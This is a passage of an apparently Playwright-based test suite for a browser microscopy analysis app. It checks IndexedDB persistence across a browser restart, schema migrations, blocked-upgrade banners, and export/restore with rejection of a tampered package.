  await page.waitForFunction(h => { const e = document.querySelector('[data-testid=edge-state]'); const t = document.querySelector('[data-testid=edge-thresholds]'); return e && e.dataset.run === 'done' && t && t.textContent.includes(`high ${h}`); }, high, { timeout: 30000 });
  await page.locator('[data-testid="edge-save"]').click();
  await page.waitForFunction(() => document.querySelector('#edge-save-why') && document.querySelector('#edge-save-why').dataset.saved);
}

check('D0', 'Setup: a persistent browser profile is filled through the UI (project, image, metadata, reference mask, saved analysis, saved experiment), then Chromium is closed and relaunched', async () => {
  const dir = fs.mkdtempSync(path.join(TMP, 'profile-'));
  let ctx1 = await persistentContext('persist-1', dir), p1 = ctx1.pages()[0] || await ctx1.newPage(); watch(p1, 'persist-1');
  const P1 = appOn(p1);
  await P1.goto('#/'); await P1.waitReady();
  await p1.getByRole('button', { name: 'New project' }).first().click();
  const dlg = p1.getByRole('dialog', { name: 'New project' }); await dlg.waitFor(); await dlg.getByLabel(/^Name/).fill('Persist demo'); await dlg.getByRole('button', { name: 'Create' }).click();
  await p1.waitForURL(/#\/project\//); const pid = decodeURIComponent(p1.url().split('#/project/')[1]);
  const imgFile = path.join(SAMPLES, 'baseline_s1.png');
  await p1.locator('input[type=file]').first().setInputFiles(imgFile);
  await p1.getByRole('link', { name: 'baseline_s1.png' }).first().waitFor({ timeout: 30000 });
  await setMetaViaUI('baseline_s1.png', { Group: 'Treated', 'Biological replicate': 'T-persist', Batch: 'B7', Notes: 'persists across a browser restart' }, { modalityIndex: 1 }, { page: p1, app: P1, pid });
  const img = await P1.imageByName('baseline_s1.png');
  await P1.route(`#/validate/${img.id}`); await P1.waitReady();
  await p1.locator('#val-file').setInputFiles(path.join(SAMPLES, 'baseline_s1_labels.png'));
  await p1.locator('#view').getByText(/^Reference imported/).waitFor({ timeout: 20000 });
  await P1.route(`#/analyze/${img.id}`); await P1.waitReady();
  await p1.getByLabel('Method preset', { exact: true }).selectOption({ label: 'Global threshold + Connected components' });
  await p1.getByLabel('Threshold value (grey level 0–255)', { exact: true }).fill('90');
  await P1.runAnalysis();
  await p1.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click(); await p1.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 });
  await P1.route(`#/validate/${img.id}`); await p1.locator('table:has(caption:has-text("Metrics:"))').waitFor({ timeout: 20000 });
  await p1.getByRole('button', { name: 'Save this validation' }).click(); await p1.locator('#view').getByText('Validation saved to the archive.').waitFor();
  await P1.route(`#/edges/${img.id}`); await setEdgeHighAndSave(p1, 210);
  const before = await p1.evaluate(RAW);
  assert(before.images.length === 1 && before.annotations.length === 1 && before.analyses.length === 1 && before.experiments.length === 1 && before.validations.length === 1, `profile filled: ${before.images.length} image, ${before.annotations.length} mask, ${before.analyses.length} analysis, ${before.validations.length} validation, ${before.experiments.length} experiment`);
  await ctx1.close();                                    // the browser process for this profile ends here
  const ctx2 = await persistentContext('persist-2', dir), p2 = ctx2.pages()[0] || await ctx2.newPage(); watch(p2, 'persist-2');
  const P2 = appOn(p2); await P2.goto('#/'); await P2.waitReady();
  const after = await p2.evaluate(RAW);
  state.persist = { before, after, dir, pid, imgId: img.id, imgFile, p2, P2, ctx2 };
  return `profile ${path.basename(dir)}: ${before.images.length} image (SHA ${before.images[0].sha256.slice(0, 10)}), ${before.annotations.length} mask, ${before.analyses.length} analysis (${before.analyses[0].count} objects), ${before.validations.length} validation, ${before.experiments.length} experiment, ${before.history} history entries written through the UI; context closed and a new Chromium launched on the same profile (page reopened at ${BASE})`;
}, { needs: ['A1'] });

check('D1', 'Research images persist (raw IndexedDB after a browser RESTART: Blob bytes == file on disk; image shown in the UI)', async () => {
  const { before, after, imgFile, P2, p2, pid } = state.persist;
  assert(JSON.stringify(before.images) === JSON.stringify(after.images), 'image records identical before and after the browser restart');
  const i = after.images[0];
  assert(i.bytesSha === sha256File(imgFile) && i.sha256 === i.bytesSha && i.type === 'image/png' && i.w === 512 && i.size === fs.statSync(imgFile).size, `stored Blob ${JSON.stringify({ sha: i.bytesSha.slice(0, 12), size: i.size, type: i.type })} == file on disk ${sha256File(imgFile).slice(0, 12)}`);
  await P2.route(`#/project/${pid}`);
  await p2.getByRole('link', { name: 'baseline_s1.png' }).first().waitFor({ timeout: 20000 });
  const decoded = await p2.evaluate(async () => { const db = await import('/js/db.js'); const im = (await db.listImages((await db.listProjects())[0].id))[0]; const b = await createImageBitmap(im.blob); return `${b.width}x${b.height}`; });
  assert(decoded === '512x512', `the persisted Blob decodes: ${decoded}`);
  return `after closing and relaunching Chromium: images store has ${after.images.length} record whose Blob is byte-identical to samples/synthetic/baseline_s1.png (SHA-256 ${i.bytesSha.slice(0, 16)}...), decodes to ${decoded}, and is listed on the project page`;
}, { needs: ['D0'] });

check('D2', 'Masks persist (reference mask and analysis label image survive the restart; decoded labels identical; Validate recomputes the same metrics)', async () => {
  const { before, after, p2, P2, imgId } = state.persist;
  assert(JSON.stringify(before.annotations) === JSON.stringify(after.annotations) && after.annotations[0].labelsSha === after.annotations[0].labelsSha256, 'annotation record + labels Blob identical; blob hash == recorded labelsSha256');
  const dec = await p2.evaluate(async () => { const db = await import('/js/db.js'), L = await import('/js/labels.js'), P = await import('/js/provenance.js'); const iid = (await db.listImages((await db.listProjects())[0].id))[0].id; const a = (await db.listAnnotations(iid))[0], an = (await db.listAnalyses({ imageId: iid }))[0]; const ref = (await L.pngBlobToLabels(a.labelsBlob, { mode: 'rgb24' })).labels, pred = (await L.pngBlobToLabels(an.labelsBlob, { mode: 'rgb24' })).labels; const ids = new Set(); for (const v of ref) if (v > 0) ids.add(v); return { refObjects: ids.size, outputHash: an.outputHash, recomputed: await P.sha256Hex(pred) }; });
  assert(dec.refObjects === 40, `the persisted reference mask decodes to 40 objects (generator placed 40): ${dec.refObjects}`);
  assert(dec.recomputed === dec.outputHash, 'the persisted analysis label image still hashes to the recorded outputHash');
  const fileLabels = sha256File(path.join(SAMPLES, 'baseline_s1_labels.png'));
  await P2.route(`#/validate/${imgId}`); await p2.locator('table:has(caption:has-text("Metrics:"))').waitFor({ timeout: 30000 });
  const t = await p2.locator('table:has(caption:has-text("Metrics:"))').innerText();
  const dice = Number((/Dice \(pixel overlap\)\s+(\d\.\d{3})/.exec(t) || [])[1]);
  const savedDice = after.validations[0].dice;
  assert(Math.abs(dice - savedDice) < 0.0006, `Validate recomputes Dice ${dice} from the persisted masks == saved validation ${savedDice.toFixed(4)}`);
  assert(after.annotations[0].w === 512 && after.annotations[0].source === 'imported', 'annotation metadata kept (size, source)');
  return `after restart: annotation labels Blob ${after.annotations[0].labelsSha.slice(0, 12)} (re-encoded from ${fileLabels.slice(0, 8)}... label PNG, decodes to ${dec.refObjects} objects), analysis labels Blob hash == outputHash ${dec.outputHash.slice(0, 12)}; Validate shows Dice ${dice} == the validation saved before the restart (${savedDice.toFixed(4)})`;
}, { needs: ['D0'] });

check('D3', 'Measurements persist (per-object table, QC and timings identical after restart; Morphometry page shows them)', async () => {
  const { before, after, p2, P2, imgId } = state.persist;
  const a0 = before.analyses[0], a1 = after.analyses[0];
  assert(JSON.stringify(a0.objects) === JSON.stringify(a1.objects) && a1.objects.length === a1.count && a1.count > 10, `${a1.objects.length} per-object records identical (count ${a1.count})`);
  assert(JSON.stringify(a0.qc) === JSON.stringify(a1.qc) && JSON.stringify(a0.timings) === JSON.stringify(a1.timings) && a1.versions.opencv === '4.12.0', 'QC, timings and versions identical');
  const o = a1.objects[0]; for (const k of ['id', 'area', 'perimeter', 'circularity', 'eqDiameter', 'solidity', 'meanIntensity', 'cx', 'cy']) assert(Number.isFinite(o[k]), `object field ${k} is a finite number (${o[k]})`);
  await P2.route(`#/morphometry/${imgId}`); await P2.waitReady();
  const objTable = p2.locator('table:has(caption:has-text("Units:"))'); await objTable.waitFor();
  const rows = await objTable.locator('tbody tr').count();
  assert(rows === a1.count, `Morphometry lists ${rows} rows from the persisted measurements`);
  const first = (await objTable.locator('tbody tr').first().innerText()).split(/\s+/).filter(Boolean);
  assert(Math.abs(Number(first[1].replace(/,/g, '')) - o.area) < 0.51 || first.some(x => Math.abs(Number(x.replace(/,/g, '')) - o.area) < 0.51), `first row shows the stored area ${o.area}: ${first.slice(0, 5).join(' ')}`);
  return `${a1.count} per-object records (area, perimeter, circularity, eq. diameter, solidity, intensity, centroid ...) + QC + timings are byte-identical in the raw analyses store after the browser restart, and the Morphometry page renders ${rows} rows from them`;
}, { needs: ['D0'] });

check('D4', 'Metadata persists (raw images.metadata after restart; inspector shows it; export: see A13)', async () => {
  const { before, after, p2, P2, pid } = state.persist;
  const m = after.images[0].metadata;
  assert(JSON.stringify(before.images[0].metadata) === JSON.stringify(m), 'metadata identical after restart');
  assert(m.group === 'Treated' && m.bioReplicate === 'T-persist' && m.batch === 'B7' && m.notes === 'persists across a browser restart' && m.modality !== 'unspecified', `stored metadata: ${JSON.stringify(m)}`);
  await P2.route(`#/project/${pid}`);
  await p2.getByRole('checkbox', { name: 'Select baseline_s1.png for metadata editing' }).check();
  const ui = await inspector(p2).evaluate(el => Object.fromEntries([...el.querySelectorAll('label')].map(l => [l.textContent.trim(), l.control ? l.control.value : null])));
  assert(ui.Group === 'Treated' && ui['Biological replicate'] === 'T-persist' && ui.Batch === 'B7' && ui.Notes === 'persists across a browser restart', `inspector after restart: ${JSON.stringify(ui).slice(0, 200)}`);
  return `group/biological replicate/batch/notes/modality in the raw store and in the UI inspector after the restart: ${JSON.stringify({ group: m.group, bio: m.bioReplicate, batch: m.batch, modality: m.modality })}`;
}, { needs: ['D0'] });

check('D5', 'Analysis configurations persist (stored config + configHash recomputable; Load restores the controls; Reproduce is bit-identical after the restart)', async () => {
  const { before, after, p2, P2, imgId } = state.persist;
  const a = after.analyses[0];
  assert(JSON.stringify(before.analyses[0].config) === JSON.stringify(a.config) && a.config.threshold.method === 'global' && a.config.threshold.value === 90 && a.config.instance.method === 'cc', `stored config: threshold ${JSON.stringify(a.config.threshold)}, instance ${a.config.instance.method}`);
  const P = await import(path.join(ROOT, 'js', 'provenance.js'));
  assert((await P.sha256Hex(P.canonicalJSON(a.config))) === a.configHash, 'configHash == SHA-256(canonical JSON of the stored config), recomputed in Node');
  assert(after.settings.includes('ui.currentImageId') && after.settings.includes('persistence.requested'), `settings store persisted: ${after.settings.join(', ')}`);
  await P2.route(`#/analyze/${imgId}`); await P2.waitReady();
  await p2.getByRole('tab', { name: 'History' }).click();
  const li = p2.locator('[aria-label="Saved analyses"] li').first();
  await li.getByRole('button', { name: 'Load' }).click();
  await p2.waitForFunction(() => [...document.querySelectorAll('#view label')].some(l => /^Threshold value/.test(l.textContent.trim()) && l.control && l.control.value === '90'), null, { timeout: 15000 });
  await li.getByRole('button', { name: 'Reproduce' }).click();
  await p2.locator('#view').getByText(/Reproduced: bit-identical/).first().waitFor({ timeout: 90000 });
  return `config (global threshold 90 + connected components) and configHash ${a.configHash.slice(0, 12)} identical after the restart; Load restores the controls; Reproduce in the NEW browser process is bit-identical (output ${a.outputHash.slice(0, 12)}); settings keys persisted: ${after.settings.join(', ')}`;
}, { needs: ['D0'] });

check('D6', 'Experiments persist (slide-8 record fields, Blobs byte-identical after restart; listed newest-first in the UI; reopen restores thresholds)', async () => {
  const { before, after, p2, P2, imgId } = state.persist;
  const e = after.experiments[0];
  assert(JSON.stringify(before.experiments) === JSON.stringify(after.experiments), 'experiment record + both Blobs identical after the restart');
  for (const k of ['id', 'imageBlob', 'edgesBlob', 'thresholds', 'createdAt']) assert(e.keys.includes(k), `experiment has field ${k}`);
  assert(!/^NOT-A-BLOB/.test(e.imageSha) && !/^NOT-A-BLOB/.test(e.edgesSha) && e.thresholds.high === 210 && e.thresholds.low === 50, `thresholds ${JSON.stringify(e.thresholds)}`);
  await P2.route(`#/edges/${imgId}`);
  await p2.waitForFunction(() => document.querySelector('[data-testid=exp-count]') && document.querySelector('[data-testid=exp-count]').textContent === '1');
  await p2.locator('.exp-item').first().getByRole('button', { name: /^Open/ }).click();
  await p2.waitForFunction(() => document.querySelector('#edge-high').value === '210');
  return `experiment ${e.id.slice(0, 8)} (fields ${e.keys.join(', ')}) survives the restart; imageBlob/edgesBlob SHA-256 ${e.imageSha.slice(0, 8)}/${e.edgesSha.slice(0, 8)} unchanged; Edge Lab lists it and "Open" restores high=210`;
}, { needs: ['D0'] });

// ---- migrations, blocked upgrades
const NODE_CFG = async () => { const Pipe = createRequire(import.meta.url)(path.join(ROOT, 'js', 'vision', 'pipeline.js')); const P = await import(path.join(ROOT, 'js', 'provenance.js')); const cfg = JSON.parse(JSON.stringify(Pipe.normalizeConfig({}))); return { cfg, hash: await P.sha256Hex(P.canonicalJSON(cfg)) }; };
/** Raw legacy-schema seeding (own code, independent of js/db.js upgrade()): creates DB version `v` (1, 2 or 3) exactly as the shipped app did. */
const SEED = async spec => {
  const open = (v, up) => new Promise((res, rej) => { const r = indexedDB.open('microscope-lab', v); r.onupgradeneeded = e => up(r.result, r.transaction, e.oldVersion); r.onsuccess = () => res(r.result); r.onerror = () => rej(r.error); r.onblocked = () => rej(new Error('blocked')); });
  const b64 = s => Uint8Array.from(atob(s), c => c.charCodeAt(0));
  const db = await open(spec.version, d => {
    const projects = d.createObjectStore('projects', { keyPath: 'id' }); projects.createIndex('byCreated', 'created');
    const images = d.createObjectStore('images', { keyPath: 'id' }); images.createIndex('byProject', 'projectId'); images.createIndex('byGroup', 'metadata.group'); images.createIndex('bySha', 'sha256');
    const analyses = d.createObjectStore('analyses', { keyPath: 'id' }); analyses.createIndex('byImage', 'imageId'); analyses.createIndex('byConfigHash', 'configHash'); analyses.createIndex('byCreated', 'created');
    d.createObjectStore('settings', { keyPath: 'key' });
    if (spec.version >= 2) {
      const an = d.createObjectStore('annotations', { keyPath: 'id' }); an.createIndex('byImage', 'imageId'); an.createIndex('byProject', 'projectId');
      const va = d.createObjectStore('validations', { keyPath: 'id' }); va.createIndex('byImage', 'imageId'); va.createIndex('byAnalysis', 'analysisId'); va.createIndex('byProject', 'projectId');
      const hi = d.createObjectStore('history', { keyPath: 'seq', autoIncrement: true }); hi.createIndex('byTs', 'ts'); analyses.createIndex('byProject', 'projectId');
      if (spec.version >= 3) hi.createIndex('byProject', 'projectId');
    }
  });
  const imgBlob = new Blob([b64(spec.imageB64)], { type: 'image/png' }), labBlob = new Blob([b64(spec.labelsB64)], { type: 'image/png' });
  const now = '2026-01-02T03:04:05.000Z';
  const stores = [...db.objectStoreNames];
  const tx = db.transaction(stores, 'readwrite');
  tx.objectStore('projects').add({ id: 'p-legacy', name: 'Legacy project', description: `seeded as schema v${spec.version}`, created: now, updated: now });
  const image = { id: 'i-legacy', projectId: 'p-legacy', name: 'baseline_s1.png', blob: imgBlob, type: 'image/png', size: imgBlob.size, sha256: spec.imageSha, width: 512, height: 512, created: now };
  if (spec.version === 1) image.group = 'Legacy-G';                                  // v1 stored the group at the top level and had no metadata object
  else image.metadata = { modality: 'Fluorescence', polarity: 'bright-on-dark', channelNote: '', objective: '', na: null, umPerPixel: null, calibrationSource: 'none', group: 'Legacy-G', bioReplicate: 'L1', techReplicate: '', batch: '', fieldSelection: '', acquired: '', notes: `v${spec.version} note` };
  tx.objectStore('images').add(image);
  const an = { id: 'a-legacy', imageId: 'i-legacy', config: spec.cfg, configHash: spec.cfgHash, labelsBlob: labBlob, labelsSha256: spec.labelsSha, outputHash: null, count: 40, objects: [{ id: 1, area: 400, perimeter: 70, circularity: 0.9 }], qc: {}, threshold: 74, scale: 1, width: 512, height: 512, timings: { total: 12 }, versions: { schema: spec.version, app: '0.9.0', opencv: '4.12.0', pipeline: '1.1.0' }, note: 'legacy analysis', created: now };
  if (spec.version >= 2) an.projectId = 'p-legacy';                                  // v1 analyses had no projectId (backfilled by the v2 migration)
  tx.objectStore('analyses').add(an);
  tx.objectStore('settings').add({ key: 'ui.currentProjectId', value: 'p-legacy' });
  if (spec.version >= 2) {
    tx.objectStore('annotations').add({ id: 'n-legacy', imageId: 'i-legacy', projectId: 'p-legacy', labelsBlob: labBlob, labelsSha256: spec.labelsSha, width: 512, height: 512, source: 'imported', annotator: '', note: 'legacy mask', created: now });
    tx.objectStore('validations').add({ id: 'v-legacy', imageId: 'i-legacy', projectId: 'p-legacy', analysisId: 'a-legacy', annotationId: 'n-legacy', metrics: { dice: 0.9, objF1: 0.8 }, created: now });
    tx.objectStore('history').add({ ts: now, action: 'create', entity: 'project', entityId: 'p-legacy', projectId: 'p-legacy', detail: { name: 'Legacy project' } });
  }
  await new Promise((res, rej) => { tx.oncomplete = res; tx.onerror = () => rej(tx.error); tx.onabort = () => rej(tx.error); });
  if (spec.hold) window.__held = db; else db.close();
  return { stores, version: db.version };
};
const EXPECT_IDX = { projects: ['byCreated'], images: ['byGroup', 'byProject', 'bySha'], analyses: ['byConfigHash', 'byCreated', 'byImage', 'byProject'], annotations: ['byImage', 'byProject'], validations: ['byAnalysis', 'byImage', 'byProject'], history: ['byProject', 'byTs'], experiments: ['byCreatedAt', 'byImage', 'byProject'], settings: [] };
const INTROSPECT = () => new Promise((res, rej) => {
  const r = indexedDB.open('microscope-lab'); r.onerror = () => rej(r.error);
  r.onsuccess = () => { const db = r.result, out = { version: db.version, stores: {} }; for (const n of db.objectStoreNames) { const s = db.transaction(n).objectStore(n); out.stores[n] = { keyPath: s.keyPath, autoIncrement: s.autoIncrement, indexes: Object.fromEntries([...s.indexNames].sort().map(i => [i, s.index(i).keyPath])) }; } db.close(); res(out); };
});

check('D7', 'Database versioning and migrations work (v1, v2 and v3 fixtures seeded raw -> v4: stores + indexes, data preserved, legacy fields migrated, app fully usable)', async () => {
  const { cfg, hash } = await NODE_CFG();
  const imgBytes = fs.readFileSync(path.join(SAMPLES, 'baseline_s1.png')), labBytes = fs.readFileSync(path.join(SAMPLES, 'baseline_s1_labels.png'));
  const lines = [];
  for (const version of [1, 2, 3]) {
    const ctx = await newContext(`migrate-v${version}`), page = await ctx.newPage(), M = appOn(page);
    await page.goto(`${BASE}/docs/troubleshooting.md`);        // same origin, no app code touches IndexedDB here
    const seeded = await page.evaluate(SEED, { version, imageB64: imgBytes.toString('base64'), labelsB64: labBytes.toString('base64'), imageSha: sha256Buf(imgBytes), labelsSha: sha256Buf(labBytes), cfg, cfgHash: hash });
    assert(seeded.version === version, `seeded raw schema v${seeded.version} with stores ${seeded.stores.join(',')}`);
    await M.goto('#/'); await M.waitReady();
    const inspected = await page.evaluate(INTROSPECT);
    assert(inspected.version === 4, `v${version} database opened by the app is now version ${inspected.version}`);
    assert(JSON.stringify(Object.keys(inspected.stores).sort()) === JSON.stringify(Object.keys(EXPECT_IDX).sort()), `stores after migration: ${Object.keys(inspected.stores).join(', ')}`);
    for (const [s, idx] of Object.entries(EXPECT_IDX)) assert(JSON.stringify(Object.keys(inspected.stores[s].indexes)) === JSON.stringify(idx), `v${version} -> v4: ${s} indexes ${Object.keys(inspected.stores[s].indexes)} (expected ${idx})`);
    assert(inspected.stores.experiments.keyPath === 'id' && inspected.stores.experiments.indexes.byCreatedAt === 'createdAt', 'experiments store: keyPath id, index byCreatedAt on createdAt');
    const raw = await page.evaluate(RAW);
    assert(raw.projects.length === 1 && raw.projects[0].name === 'Legacy project', 'project preserved');
    assert(raw.images[0].bytesSha === sha256Buf(imgBytes) && raw.images[0].sha256 === sha256Buf(imgBytes), 'original image bytes preserved (SHA-256 unchanged)');
    assert(raw.images[0].metadata && raw.images[0].metadata.group === 'Legacy-G' && 'bioReplicate' in raw.images[0].metadata && 'umPerPixel' in raw.images[0].metadata, `metadata object present with legacy group kept: ${JSON.stringify(raw.images[0].metadata).slice(0, 120)}`);
    assert(raw.analyses[0].projectId === 'p-legacy' && raw.analyses[0].count === 40 && raw.analyses[0].objects.length === 1 && raw.analyses[0].configHash === hash, 'analysis preserved; projectId backfilled for v1');
    if (version >= 2) assert(raw.annotations.length === 1 && raw.validations.length === 1 && raw.history >= 1 && raw.images[0].metadata.notes === `v${version} note`, `annotation, validation, history and metadata preserved: ${raw.annotations.length}/${raw.validations.length}/${raw.history}`);
    // the migrated archive is fully usable: UI lists it, the image analyses and saves, an experiment saves, export verifies
    await M.route('#/'); assert((await page.locator('#view').innerText()).includes('Legacy project'), 'Projects page lists the migrated project');
    await M.route('#/project/p-legacy'); await page.getByRole('link', { name: 'baseline_s1.png' }).first().waitFor({ timeout: 20000 });
    await M.route('#/analyze/i-legacy'); await M.waitReady(); const n = await M.runAnalysis();
    await page.getByRole('button', { name: /^Save (to archive|as new analysis)$/ }).click(); await page.locator('#view').getByText(/^Saved as analysis #/).waitFor({ timeout: 15000 });
    await M.route('#/edges/i-legacy'); await setEdgeHighAndSave(page, 180);
    const file = await M.exportProjectViaUI('Legacy project'); const pkg = JSON.parse(fs.readFileSync(file, 'utf8'));
    assert(pkg.schemaVersion === 4 && pkg.images.length === 1 && pkg.analyses.length === 2 && pkg.experiments.length === 1, `export after migration: schema ${pkg.schemaVersion}, ${pkg.analyses.length} analyses, ${pkg.experiments.length} experiment`);
    await M.route('#/archive'); await page.getByRole('button', { name: 'Verify archive' }).click(); await page.locator('#view').getByText(/match their recorded SHA-256 hashes/).waitFor({ timeout: 60000 });
    lines.push(`v${version}->v4 ok (${n} objects analysed on the migrated image)`);
    await ctx.close();
  }
  // a database from a NEWER version of the app is refused gracefully (no crash, no data change)
  const ctxF = await newContext('migrate-future'), pf = await ctxF.newPage(), F = appOn(pf);
  await pf.goto(`${BASE}/docs/troubleshooting.md`);
  await pf.evaluate(() => new Promise((res, rej) => { const r = indexedDB.open('microscope-lab', 9); r.onupgradeneeded = () => r.result.createObjectStore('projects', { keyPath: 'id' }); r.onsuccess = () => { r.result.close(); res(); }; r.onerror = () => rej(r.error); }));
  await F.goto('#/learn/about');
  await pf.locator('[data-banner="db-unavailable"]').waitFor({ timeout: 20000 });
  const fb = await pf.locator('[data-banner="db-unavailable"]').innerText();
  assert(/storage unavailable/i.test(fb) && (await pf.locator('#view h1').count()) === 1, `newer-version database -> banner "${fb.replace(/\s+/g, ' ').slice(0, 140)}", Learn pages still render`);
  const still = await pf.evaluate(() => indexedDB.databases().then(d => d.find(x => x.name === 'microscope-lab').version));
  assert(still === 9, `the newer database was left untouched (version ${still})`);
  await ctxF.close();
  return `${lines.join('; ')}; stores = projects, images, analyses, settings, annotations, validations, history, experiments; every index of the v4 schema present (incl. history.byProject from v3 and experiments.byCreatedAt/byImage/byProject from v4); legacy v1 top-level group lifted into metadata, analysis.projectId backfilled; originals byte-identical; after migration the UI lists, analyses, saves, saves an experiment, exports and "Verify archive" passes; a v9 database is refused with a "Browser storage unavailable" banner and left untouched`;
}, { needs: ['A1'] });

check('D8', 'Blocked upgrades are handled (older connection held open -> "Database update waiting" banner -> app continues when it closes; database deleted in another tab -> "Reload needed")', async () => {
  const { cfg, hash } = await NODE_CFG();
  const imgBytes = fs.readFileSync(path.join(SAMPLES, 'baseline_s1.png')), labBytes = fs.readFileSync(path.join(SAMPLES, 'baseline_s1_labels.png'));
  const ctx = await newContext('blocked'), old = await ctx.newPage(), app = await ctx.newPage(); const M = appOn(app);
  await old.goto(`${BASE}/docs/troubleshooting.md`);
  await old.evaluate(SEED, { version: 3, hold: true, imageB64: imgBytes.toString('base64'), labelsB64: labBytes.toString('base64'), imageSha: sha256Buf(imgBytes), labelsSha: sha256Buf(labBytes), cfg, cfgHash: hash });
  assert(await old.evaluate(() => window.__held.version) === 3, 'an "old tab" holds a v3 connection that ignores versionchange');
  await app.goto(`${BASE}/`);
  const banner = app.locator('[data-banner="db-blocked"]'); await banner.waitFor({ timeout: 20000 });
  const bt = await banner.innerText();
  assert(/Database update waiting/.test(bt) && /Close other tabs/i.test(bt) && /Retry/.test(bt), `blocked banner: "${bt.replace(/\s+/g, ' ')}"`);
  assert((await old.evaluate(() => indexedDB.databases().then(d => d.find(x => x.name === 'microscope-lab').version))) === 3, 'the upgrade has not happened while blocked (no partial migration)');
  await old.evaluate(() => { window.__held.close(); });
  await app.waitForSelector('#view:not([aria-busy="true"])', { timeout: 30000 });
  await app.waitForFunction(() => !document.querySelector('[data-banner="db-blocked"]'), null, { timeout: 15000 });
  await M.waitReady();
  assert((await app.evaluate(INTROSPECT)).version === 4 && (await app.locator('#view').innerText()).includes('Legacy project'), 'after the old connection closed the app finished the upgrade and shows the migrated data');
  // the opposite direction: another tab deletes the database while the app is open -> the app closes its connection and asks for a reload
  await old.evaluate(() => new Promise((res, rej) => { const r = indexedDB.deleteDatabase('microscope-lab'); r.onsuccess = () => res(); r.onerror = () => rej(r.error); r.onblocked = () => res(); }));
  const vb = app.locator('[data-banner="db-version"]'); await vb.waitFor({ timeout: 20000 });
  const vt = await vb.innerText(); assert(/Reload needed/.test(vt) && /Reload/.test(vt), `version-change banner: "${vt.replace(/\s+/g, ' ').slice(0, 160)}"`);
  await vb.getByRole('button', { name: 'Reload' }).click(); await app.waitForSelector('#view:not([aria-busy="true"])'); await M.waitReady();
  assert(!(await app.locator('#view').innerText()).includes('Legacy project') && (await app.evaluate(INTROSPECT)).version === 4, 'after Reload the app runs on a fresh v4 database');
  await ctx.close();
  return `a v3 connection that never closes: app shows "Database update waiting ... Close other tabs" + Retry, the database stays at v3 (no partial migration), the app continues automatically once the old tab closes (v4, migrated data visible); deleteDatabase from another tab -> "Reload needed" banner -> Reload gives a clean v4 database`;
}, { needs: ['D7'] });

check('D9', 'Export and restoration work (export from the working profile, restore into an EMPTY profile: every record identical by content; tampered package refused without writing)', async () => {
  assert(state.exportFile && fs.existsSync(state.exportFile), 'export file from A16');
  const orig = JSON.parse(fs.readFileSync(state.exportFile, 'utf8'));
  const ctx = await newContext('restore'), page = await ctx.newPage(), R = appOn(page);
  await R.goto('#/archive'); await R.waitReady();
  assert((await R.dbCall(async () => (await (await import('/js/db.js')).listProjects()).length)) === 0, 'restore target is an empty profile');
  // tampered copy first: one flipped base64 character inside the first original
  const bad = JSON.parse(JSON.stringify(orig)); const b = bad.images[0].original.base64; bad.images[0].original.base64 = b.slice(0, 200) + (b[200] === 'A' ? 'B' : 'A') + b.slice(201);
  const badFile = path.join(TMP, 'tampered.msrl.json'); fs.writeFileSync(badFile, JSON.stringify(bad));
  await page.locator('input[type=file]').first().setInputFiles(badFile);
  await page.waitForFunction(() => document.getElementById('status-pill').dataset.state === 'error', null, { timeout: 20000 });
  await page.locator('#status-pill').click();
  const refusal = (await page.locator('#status-details').innerText()).replace(/\s+/g, ' ').trim(); await page.keyboard.press('Escape');
  assert(/sha-?256|hash|integrity|does not match|mismatch|verif/i.test(refusal), `the tampered package is refused with a hash/integrity message: "${refusal.slice(0, 200)}"`);
  assert((await R.dbCall(async () => (await (await import('/js/db.js')).listProjects()).length)) === 0, 'a tampered package wrote nothing');
  const junk = path.join(TMP, 'junk.msrl.json'); fs.writeFileSync(junk, '{"format":"something-else"}');
  await page.locator('input[type=file]').first().setInputFiles(junk);
  await page.waitForTimeout(800); assert((await R.dbCall(async () => (await (await import('/js/db.js')).listProjects()).length)) === 0, 'a foreign JSON file wrote nothing');
  // the real restore through the UI
  await page.locator('input[type=file]').first().setInputFiles(state.exportFile);
  await page.locator('#view').getByText(/All hashes verified\./).waitFor({ timeout: 90000 });
  const fp = async pg => pg.evaluate(async () => { const db = await import('/js/db.js'); const sha = async b => [...new Uint8Array(await crypto.subtle.digest('SHA-256', await b.arrayBuffer()))].map(x => x.toString(16).padStart(2, '0')).join(''); const proj = (await db.listProjects())[0]; const o = { name: proj.name, images: [], analyses: [], annotations: [], validations: [], experiments: [] };
    for (const i of await db.listImages(proj.id)) { o.images.push([i.name, await sha(i.blob), JSON.stringify(i.metadata, Object.keys(i.metadata).sort())].join('|')); for (const n of await db.listAnnotations(i.id)) o.annotations.push([i.name, await sha(n.labelsBlob), n.source].join('|')); }
    for (const a of await db.listAnalyses({ projectId: proj.id })) o.analyses.push([a.configHash, a.outputHash, await sha(a.labelsBlob), a.count, JSON.stringify(a.objects)].join('|'));
    for (const v of await db.listValidations({ projectId: proj.id })) o.validations.push(JSON.stringify(v.metrics));
    for (const e of await db.listExperiments({ projectId: proj.id })) o.experiments.push([await sha(e.imageBlob), await sha(e.edgesBlob), JSON.stringify(e.thresholds), e.createdAt].join('|'));
    for (const k of Object.keys(o)) if (Array.isArray(o[k])) o[k].sort(); return o; });
  const restored = await fp(page);
  // the same fingerprint computed on the ORIGINAL profile (context A) for the project that was exported
  const originalFp = await pageA.evaluate(async pid => { const db = await import('/js/db.js'); const sha = async b => [...new Uint8Array(await crypto.subtle.digest('SHA-256', await b.arrayBuffer()))].map(x => x.toString(16).padStart(2, '0')).join(''); const proj = await db.getProject(pid); const o = { name: proj.name, images: [], analyses: [], annotations: [], validations: [], experiments: [] };
    for (const i of await db.listImages(proj.id)) { o.images.push([i.name, await sha(i.blob), JSON.stringify(i.metadata, Object.keys(i.metadata).sort())].join('|')); for (const n of await db.listAnnotations(i.id)) o.annotations.push([i.name, await sha(n.labelsBlob), n.source].join('|')); }
    for (const a of await db.listAnalyses({ projectId: proj.id })) o.analyses.push([a.configHash, a.outputHash, await sha(a.labelsBlob), a.count, JSON.stringify(a.objects)].join('|'));
    for (const v of await db.listValidations({ projectId: proj.id })) o.validations.push(JSON.stringify(v.metrics));
    for (const e of await db.listExperiments({ projectId: proj.id })) o.experiments.push([await sha(e.imageBlob), await sha(e.edgesBlob), JSON.stringify(e.thresholds), e.createdAt].join('|'));
    for (const k of Object.keys(o)) if (Array.isArray(o[k])) o[k].sort(); return o; }, state.pid);
  // the original has gained records since the export (A4 re-imported a copy, later checks added analyses): compare against what the package itself contains
  const expectCount = { images: orig.images.length, analyses: orig.analyses.length, annotations: orig.annotations.length, validations: orig.validations.length, experiments: orig.experiments.length };
